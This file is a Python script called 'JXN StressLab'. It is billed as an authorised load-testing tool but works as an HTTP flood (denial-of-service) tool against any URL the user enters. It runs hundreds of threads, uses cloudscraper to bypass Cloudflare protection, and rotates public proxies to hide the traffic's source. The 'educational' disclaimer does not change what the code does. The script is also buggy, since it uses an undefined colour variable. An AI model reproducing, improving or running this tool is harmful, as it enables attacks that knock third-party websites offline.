#!/usr/bin/env python3
import os, sys, time, random, requests, cloudscraper, signal
from concurrent.futures import ThreadPoolExecutor
from colorama import init, Fore, Style

init(autoreset=True)
G = Fore.GREEN; R = Fore.RED; Y = Fore.YELLOW; B = Fore.BLUE; M = Fore.MAGENTA; X = Style.RESET_ALL

class StressLab:
    def __init__(self): self.sent = 0; self.running = True
    def banner(self):
        os.system('clear')
        print(f"""{M}
╔══════════════════════════════════════════════════════════════╗
║{G}   ███████╗████████╗██████╗ ███████╗███████╗███████╗██╗     {M}║
║{G}   ██╔════╝╚══██╔══╝██╔══██╗██╔════╝██╔════╝██╔════╝██║     {M}║
║{G}   ███████╗   ██║   ██████╔╝█████╗  ███████╗███████╗██║     {M}║
║{G}   ╚════██║   ██║   ██╔══██╗██╔══╝  ╚════██║╚════██║██║     {M}║
║{G}   ███████║   ██║   ██║  ██║███████╗███████║███████║███████╗{M}║
║{G}   ╚══════╝   ╚═╝   ╚═╝  ╚═╝╚══════╝╚══════╝╚══════╝╚══════╝{M}║
╠══════════════════════════════════════════════════════════════╣
║{C}         JXN STRESSLAB — ADVANCED LOAD TESTING v3{M}           ║
║{C}                BY JONNEL X NEXUS — 2025{M}                     ║
╚══════════════════════════════════════════════════════════════╝{X}
{Y}    Educational & Authorized Testing Only | MIT License{X}
""")

    def load_proxies(self):
        return [l.strip() for l in open('proxies.txt', 'r', errors='ignore')] if os.path.exists('proxies.txt') else []

    def test_target(self, url, threads, duration):
        proxies = self.load_proxies()
        scraper = cloudscraper.create_scraper()
        end = time.time() + duration
        def hit():
            while time.time() < end and self.running:
                try:
                    p = {'http': f'http://{random.choice(proxies)}'} if proxies else None
                    scraper.get(url, proxies=p, timeout=10)
                    self.sent += 1
                    print(f"{G}    [+] Requests: {self.sent} | Threads: {threads} | Target: {url[:45]}{X}", end='\r')
                except: pass
        print(f"{G}    [LAUNCH] High-load test started...{X}")
        with ThreadPoolExecutor(max_workers=threads) as pool:
            for _ in range(threads): pool.submit(hit)
        print(f"\n{G}    [DONE] Test completed — {self.sent}+ requests delivered{X}")

    def run(self):
        signal.signal(signal.SIGINT, lambda s,f: sys.exit(f"\n{R}    Test terminated by user{X}"))
        while 1:
            self.banner()
            print(f"{C}    [1]{G} Start HTTP Load Test")
            print(f"{C}    [2]{G} Update Proxy List")
            print(f"{C}    [3]{G} Exit{X}\n")
            c = input(f"{M}    STRESSLAB > {X}").strip()
            if c == "1":
                url = input(f"{Y}    Target URL → {X}").strip()
                if not url.startswith('http'): url = 'https://' + url
                t = int(input(f"{Y}    Threads (300-1000) → {X}") or 700)
                d = int(input(f"{Y}    Duration (sec) → {X}") or 300)
                self.test_target(url, t, d)
                input(f"\n{Y}    Press Enter to continue...{X}")
            elif c == "2":
                os.system('wget -q --show-progress https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt -O proxies.txt')
                print(f"{G}    Proxy list refreshed!{X}")
            elif c == "3":
                print(f"{R}    Jonnel X Nexus — Stay elite.{X}"); break

if __name__ == '__main__':
    StressLab().run()
